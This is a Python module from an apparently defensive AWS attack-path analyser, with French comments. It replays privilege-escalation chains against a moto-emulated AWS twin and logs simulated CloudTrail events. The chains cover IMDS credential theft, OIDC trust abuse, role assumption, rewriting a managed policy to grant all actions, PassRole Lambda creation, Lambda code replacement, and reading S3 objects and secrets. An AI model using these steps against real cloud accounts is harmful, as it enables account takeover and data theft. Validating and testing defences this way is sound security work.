"""Rejoue les chemins trouvés, étape par étape, contre le jumeau AWS.

But : ne pas croire le graphe sur parole. Chaque étape porte sa preuve :

- « api »    : appel réel, autorisé ou refusé par le contrôle IAM de moto ;
- « modèle » : moto ne simule pas cette étape (SSRF, confiance OIDC, PassRole,
  exécution Lambda). On relit alors la configuration en direct et on la fait
  juger par notre évaluateur. C'est une preuve plus faible, donc étiquetée.
"""

from __future__ import annotations

import json
import re
import uuid
from collections.abc import Callable
from dataclasses import dataclass, field
from datetime import UTC, datetime
from typing import Any

import boto3
from botocore.exceptions import ClientError

from ..collect import Collector
from ..config import Config
from ..graph import Edge, Path, build
from ..model import Inventory
from .seed import _zip
from .twin import Twin

ATTACKER_IP = "203.0.113.66"  # plage réservée à la documentation (RFC 5737)
PIRATE_SUBJECT = "repo:attaquant/depot-pirate:ref:refs/heads/main"
# CloudTrail suffixe certaines API Lambda par leur version.
EVENT_NAMES = {
    "CreateFunction": "CreateFunction20150331",
    "UpdateFunctionCode": "UpdateFunctionCode20150331v2",
}
ADMIN_DOC = json.dumps(
    {
        "Version": "2012-10-17",
        "Statement": [{"Effect": "Allow", "Action": "*", "Resource": "*"}],
    }
)


@dataclass
class Step:
    edge: Edge
    ok: bool
    proof: str  # "api" ou "modèle"
    detail: str
    events: list[dict[str, Any]] = field(default_factory=list)


@dataclass
class Replay:
    path: Path
    steps: list[Step]

    @property
    def reached(self) -> bool:
        return len(self.steps) == len(self.path.edges) and all(s.ok for s in self.steps)


class Attacker:
    def __init__(self, twin: Twin, cfg: Config) -> None:
        self.twin, self.cfg = twin, cfg
        self.auditor = twin.session()
        self.session: boto3.Session | None = None
        self.identity: dict[str, Any] = {}
        self.events: list[dict[str, Any]] = []
        self.changed = False
        self.inv: Inventory = Collector(self.auditor, twin.endpoint).collect()

    # --- Outils ------------------------------------------------------------------
    def _call(self, service: str, operation: str, **params: Any) -> dict[str, Any]:
        """Appel AWS avec les identifiants volés, permissions vérifiées, événement enregistré."""
        if self.session is None:
            raise RuntimeError("aucun identifiant volé à ce stade")
        client = self.session.client(service, endpoint_url=self.twin.endpoint)
        api = client.meta.method_to_api_mapping[operation]
        self.changed |= not operation.startswith(("get_", "list_", "assume_"))
        error = None
        try:
            with self.twin.enforced():
                return getattr(client, operation)(**params)
        except ClientError as exc:
            error = exc.response["Error"]["Code"]
            raise
        finally:
            self._record(service, api, params, error, self.identity)

    def _record(
        self, service: str, api: str, params: dict[str, Any], error: str | None, who: dict[str, Any]
    ) -> None:
        clean = {
            k[0].lower() + k[1:]: v for k, v in params.items() if not isinstance(v, bytes | dict)
        }
        if service == "s3" and "bucket" in clean:
            clean["bucketName"] = clean.pop("bucket")
        event = {
            "eventVersion": "1.11",
            "eventID": str(uuid.uuid4()),
            "eventTime": datetime.now(UTC).strftime("%Y-%m-%dT%H:%M:%SZ"),
            "eventSource": f"{service}.amazonaws.com",
            "eventName": EVENT_NAMES.get(api, api),
            "awsRegion": self.auditor.region_name,
            "sourceIPAddress": ATTACKER_IP,
            "userAgent": "aws-cli/2.31.0",
            "userIdentity": who,
            "requestParameters": clean,
        }
        if error:
            event["errorCode"] = error
        self.events.append(event)

    def _become(self, role_node: str, session_name: str) -> None:
        """Le service AWS remet les identifiants du rôle : l'attaquant les récupère."""
        role = self.inv.principal(role_node)
        sts = self.auditor.client("sts", endpoint_url=self.twin.endpoint)
        self._use(sts.assume_role(RoleArn=role.arn, RoleSessionName=session_name), role.name)

    def _use(self, answer: dict[str, Any], role: str) -> None:
        creds = answer["Credentials"]
        self.session = self.twin.session(
            creds["AccessKeyId"], creds["SecretAccessKey"], creds["SessionToken"]
        )
        self.identity = {
            "type": "AssumedRole",
            "arn": answer["AssumedRoleUser"]["Arn"],
            "accountId": self.inv.account,
            "accessKeyId": creds["AccessKeyId"],
            "sessionContext": {"sessionIssuer": {"type": "Role", "userName": role}},
        }

    def _still_open(self, edge: Edge) -> bool:
        """Demande au moteur si l'étape existe, sur la configuration lue en direct."""
        if self.changed:  # l'attaquant a modifié le compte : on relit tout
            self.inv = Collector(self.auditor, self.twin.endpoint).collect()
            self.changed = False
        return edge.key in {e.key for e in build(self.inv, self.cfg)}

    # --- Étapes ------------------------------------------------------------------
    def _exploit(self, edge: Edge) -> str:
        return "point d'entrée joignable"

    def _imds(self, edge: Edge) -> str:
        name = edge.src.split(":")[1].split("#")[0]
        vm = next(w.id for w in self.inv.workloads.values() if w.kind == "ec2" and w.name == name)
        self._become(edge.dst, vm)
        if edge.technique == "imds_theft":
            self.identity["sessionContext"]["ec2RoleDelivery"] = "1.0"
        self._call("sts", "get_caller_identity")
        return f"identifiants du rôle obtenus, session {vm}"

    def _function_role(self, edge: Edge) -> str:
        self._become(edge.dst, edge.src.split(":", 1)[1])
        self._call("sts", "get_caller_identity")
        return "identifiants lus dans l'environnement de la fonction"

    def _oidc(self, edge: Edge) -> str:
        role = self.inv.principal(edge.dst)
        sts = self.auditor.client("sts", endpoint_url=self.twin.endpoint)
        params = {"RoleArn": role.arn, "RoleSessionName": "GitHubActions"}
        answer = sts.assume_role_with_web_identity(**params, WebIdentityToken="jeton-factice")  # nosec B106
        who = {
            "type": "WebIdentityUser",
            "userName": PIRATE_SUBJECT,
            "identityProvider": "token.actions.githubusercontent.com",
        }
        self._record("sts", "AssumeRoleWithWebIdentity", params, None, who)
        self._use(answer, role.name)
        return f"rôle pris avec le sujet {PIRATE_SUBJECT}"

    def _key(self, edge: Edge) -> str:
        user = self.inv.principal(edge.dst)
        key = self.twin.keys[user.name]
        self.session = self.twin.session(key["id"], key["secret"])
        self.identity = {
            "type": "IAMUser",
            "arn": user.arn,
            "userName": user.name,
            "accessKeyId": key["id"],
        }
        self._call("sts", "get_caller_identity")
        return f"clé de {user.name} utilisable"

    def _assume(self, edge: Edge) -> str:
        role = self.inv.principal(edge.dst)
        answer = self._call("sts", "assume_role", RoleArn=role.arn, RoleSessionName="rebond")
        self._use(answer, role.name)
        return f"rôle {role.name} pris"

    def _policy_version(self, edge: Edge) -> str:
        arn = self.inv.principal(edge.src).managed_policies[0]
        self._call(
            "iam", "create_policy_version",
            PolicyArn=arn, PolicyDocument=ADMIN_DOC, SetAsDefault=True,
        )  # fmt: skip
        users = self._call("iam", "list_users")["Users"]  # impossible avant l'élévation
        return f"politique réécrite en *:*, {len(users)} utilisateur(s) listé(s)"

    def _passrole_lambda(self, edge: Edge) -> str:
        role = self.inv.principal(edge.dst)
        name = "maintenance-tmp"
        self._call(
            "lambda", "create_function",
            FunctionName=name, Runtime="python3.13", Role=role.arn,
            Handler="index.handler", Code={"ZipFile": _zip()},
        )  # fmt: skip
        self._become(edge.dst, name)
        return f"fonction {name} créée avec le rôle {role.name}"

    def _lambda_code(self, edge: Edge) -> str:
        name = edge.dst.split(":", 1)[1]
        self._call("lambda", "update_function_code", FunctionName=name, ZipFile=_zip())
        return f"code de {name} remplacé"

    def _read_s3(self, edge: Edge) -> str:
        bucket = edge.dst.split(":", 1)[1]
        key = "exports/dossier-0001.txt"
        body = self._call("s3", "get_object", Bucket=bucket, Key=key)["Body"].read()
        return f"{len(body)} octets lus dans {bucket}/{key}"

    def _read_secret(self, edge: Edge) -> str:
        name = edge.dst.split(":", 1)[1]
        self._call("secretsmanager", "get_secret_value", SecretId=name)
        return f"secret {name} lu"

    # technique -> (fonction, étape entièrement jugée par l'API ?)
    def _handler(self, technique: str) -> tuple[Callable[[Edge], str], bool] | None:
        return {
            "exploit_web": (self._exploit, False),
            "admin_port": (self._exploit, False),
            "public_function": (self._exploit, False),
            "imds_theft": (self._imds, False),
            "shell_role": (self._imds, False),
            "function_role": (self._function_role, False),
            "oidc_any_repo": (self._oidc, False),
            "leaked_key": (self._key, False),
            "assume_role": (self._assume, True),
            "policy_version": (self._policy_version, True),
            "passrole_lambda": (self._passrole_lambda, False),
            "lambda_code": (self._lambda_code, True),
            "read_s3": (self._read_s3, True),
            "read_secret": (self._read_secret, True),
        }.get(technique)

    def run(self, path: Path) -> Replay:
        steps: list[Step] = []
        for edge in path.edges:
            self.events = []
            found = self._handler(edge.technique)
            if found is None:
                steps.append(Step(edge, False, "modèle", "technique non rejouable dans ce lab"))
                break
            action, by_api = found
            proof = "api" if by_api else "modèle"
            if not by_api and not self._still_open(edge):
                steps.append(Step(edge, False, proof, "bloqué par la configuration actuelle"))
                break
            try:
                steps.append(Step(edge, True, proof, action(edge), self.events))
            except ClientError as exc:
                detail = re.sub(r"\s+", " ", exc.response["Error"]["Code"])
                steps.append(Step(edge, False, "api", f"refusé par l'API : {detail}", self.events))
                break
        return Replay(path, steps)


def replay_all(
    twin: Twin, cfg: Config, paths: list[Path], prepare: Callable[[], None]
) -> list[Replay]:
    """Un environnement neuf par chemin : une attaque ne doit pas profiter de la précédente."""
    out = []
    for path in paths:
        prepare()
        out.append(Attacker(twin, cfg).run(path))
    return out
